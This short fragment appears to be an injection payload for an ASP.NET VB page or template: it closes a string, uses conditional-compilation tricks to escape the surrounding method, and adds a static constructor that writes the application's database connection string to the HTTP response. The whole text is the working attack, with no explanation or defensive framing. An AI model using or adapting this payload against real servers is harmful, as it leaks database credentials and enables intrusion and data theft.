:",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Write(System.Configuration.ConfigurationManager.ConnectionStrings(0).ConnectionString)
r.End'/
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
